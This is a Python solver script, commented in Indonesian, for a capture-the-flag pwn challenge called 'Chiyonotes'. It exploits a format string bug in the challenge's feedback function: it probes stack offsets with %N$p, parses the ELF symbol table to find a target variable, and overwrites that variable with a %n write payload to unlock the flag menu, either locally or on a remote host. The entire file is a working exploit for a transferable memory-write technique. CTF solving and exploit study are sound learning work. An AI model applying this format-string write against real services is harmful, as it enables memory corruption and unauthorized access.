#!/usr/bin/env python3
"""
Solver untuk chall pwn "Chiyonotes".

Vuln: printf(feedback) di submit_feedback() -- format string bug,
feedback dibaca langsung dari user tanpa "%s".

Teknik:
  1. Kalibrasi offset argumen posisi buffer `feedback` di stack
     (gak di-hardcode -> tetep jalan walau environment beda).
  2. Baca alamat `is_chiyono_trusted` langsung dari symbol table
     binary (gak di-hardcode -> tetep jalan walau di-build ulang,
     SELAMA binary gak di-strip & gak PIE).
  3. Overwrite `is_chiyono_trusted` jadi 1337 pakai "%<width>x%<pos>$n".
  4. Pilih menu 99 buat baca flag.

Pakai:
    python3 solve.py                -> jalanin lokal ./chiyonotes
    python3 solve.py HOST PORT      -> connect ke remote (server CTF)
"""

import sys, socket, struct, select, time, os, pty

BINARY = "../dist/chiyonotes"
TARGET_SYMBOL = "is_chiyono_trusted"
WRITE_VALUE = 1337


# ---------- ELF symbol table parser (gak butuh pyelftools/pwntools) ----------
def get_symbol_address(path, name):
    with open(path, "rb") as f:
        data = f.read()
    assert data[:4] == b"\x7fELF", "bukan file ELF"
    assert data[4] == 2, "cuma support ELF64"

    e_shoff = struct.unpack_from("<Q", data, 0x28)[0]
    e_shentsize = struct.unpack_from("<H", data, 0x3A)[0]
    e_shnum = struct.unpack_from("<H", data, 0x3C)[0]
    e_shstrndx = struct.unpack_from("<H", data, 0x3E)[0]

    def section(i):
        off = e_shoff + i * e_shentsize
        name_off, s_type, _flags, _addr, offset, size, _link, _info, _align, entsize = \
            struct.unpack_from("<IIQQQQIIQQ", data, off)
        return dict(name_off=name_off, offset=offset, size=size, entsize=entsize)

    shstr = section(e_shstrndx)
    shstrtab = data[shstr["offset"]: shstr["offset"] + shstr["size"]]

    def sh_name(sec):
        end = shstrtab.index(b"\x00", sec["name_off"])
        return shstrtab[sec["name_off"]: end].decode()

    symtab = strtab = None
    for i in range(e_shnum):
        sec = section(i)
        n = sh_name(sec)
        if n == ".symtab":
            symtab = sec
        elif n == ".strtab":
            strtab = sec
    if symtab is None:
        raise RuntimeError("binary stripped, .symtab gak ada -- cari alamat manual via disassembly")

    strtab_data = data[strtab["offset"]: strtab["offset"] + strtab["size"]]
    count = symtab["size"] // symtab["entsize"]
    for i in range(count):
        off = symtab["offset"] + i * symtab["entsize"]
        st_name, _info, _other, _shndx, st_value, _size = \
            struct.unpack_from("<IBBHQQ", data, off)
        end = strtab_data.index(b"\x00", st_name)
        if strtab_data[st_name:end].decode() == name:
            return st_value
    raise RuntimeError(f"symbol {name} gak ketemu di .symtab")


# ---------- tube: lokal (pty) atau remote (socket) ----------
class LocalTube:
    def __init__(self, path):
        abspath = os.path.abspath(path)
        pid, fd = pty.fork()
        if pid == 0:
            os.chdir(os.path.dirname(abspath))
            os.execv(abspath, [abspath])
        self.fd = fd

    def send(self, data):
        os.write(self.fd, data)

    def recv(self, timeout=0.4):
        out, end = b"", time.time() + timeout
        while time.time() < end:
            r, _, _ = select.select([self.fd], [], [], 0.05)
            if r:
                try:
                    chunk = os.read(self.fd, 65536)
                except OSError:
                    break
                if not chunk:
                    break
                out += chunk
                end = time.time() + timeout
        return out


class RemoteTube:
    def __init__(self, host, port):
        self.s = socket.create_connection((host, port))

    def send(self, data):
        self.s.sendall(data)

    def recv(self, timeout=0.4):
        self.s.settimeout(timeout)
        out = b""
        try:
            while True:
                chunk = self.s.recv(65536)
                if not chunk:
                    break
                out += chunk
        except socket.timeout:
            pass
        return out


def sendline(io, data):
    io.send(data + b"\n")


def recvuntil(io, marker, timeout=5):
    buf, end = b"", time.time() + timeout
    while marker not in buf and time.time() < end:
        buf += io.recv(0.3)
    return buf


# ---------- exploit ----------
def find_offset(io):
    """Cari posisi argumen (%N$p) yang nunjuk ke 8 byte pertama buffer feedback."""
    marker = b"OFFSETPR"  # pas 8 byte, biar gampang dicocokin sbg satu qword
    sendline(io, b"77")
    recvuntil(io, b"saranmu:")
    probe = marker + b" " + b" ".join(b"%%%d$p" % i for i in range(1, 20)) + b"\n"
    io.send(probe)
    out = io.recv(0.5)
    target_val = int.from_bytes(marker, "little")
    pat = b"0x" + format(target_val, "x").encode()
    if pat in out:
        # "dikirim:" dipake sbg separator (bukan "...\r\n") krn lewat pty lokal
        # ada \r\n, tapi lewat socket/nc asli cuma \n -- .split() tanpa arg
        # udah otomatis mecah di whitespace apa pun (spasi/\r/\n), jadi aman.
        tokens = out.split(b"dikirim:", 1)[-1].split()
        # tokens[0] = teks literal "OFFSETPR" (bukan hasil %p), jadi
        # tokens[i] untuk i>=1 persis = posisi argumen ke-i -> index == posisi
        if pat in tokens:
            return tokens.index(pat)
    raise RuntimeError("gagal kalibrasi offset, cek manual (mungkin stack layout beda)")


def write_value(io, offset, address, value):
    pos = offset + 2  # directive dipaddingin pas 16 byte (2 slot) -> address di slot ke-(offset+2)
    directive = f"%{value}x%{pos}$n".encode()
    assert len(directive) <= 16, "directive kepanjangan, revisi padding/posisi manual"
    directive += b"A" * (16 - len(directive))
    payload = directive + struct.pack("<Q", address) + b"\n"

    sendline(io, b"77")
    recvuntil(io, b"saranmu:")
    io.send(payload)
    io.recv(0.4)


def main():
    if len(sys.argv) == 3:
        io = RemoteTube(sys.argv[1], int(sys.argv[2]))
    else:
        io = LocalTube(BINARY)

    addr = get_symbol_address(BINARY, TARGET_SYMBOL)
    print(f"[*] alamat {TARGET_SYMBOL}: {hex(addr)}")

    io.recv(0.3)
    offset = find_offset(io)
    print(f"[*] offset argumen buffer feedback: {offset}")

    write_value(io, offset, addr, WRITE_VALUE)
    print(f"[*] {TARGET_SYMBOL} ditulis jadi {WRITE_VALUE}, buka menu 99...")

    sendline(io, b"99")
    out = io.recv(1.0).decode(errors="replace")
    print(out)


if __name__ == "__main__":
    main()
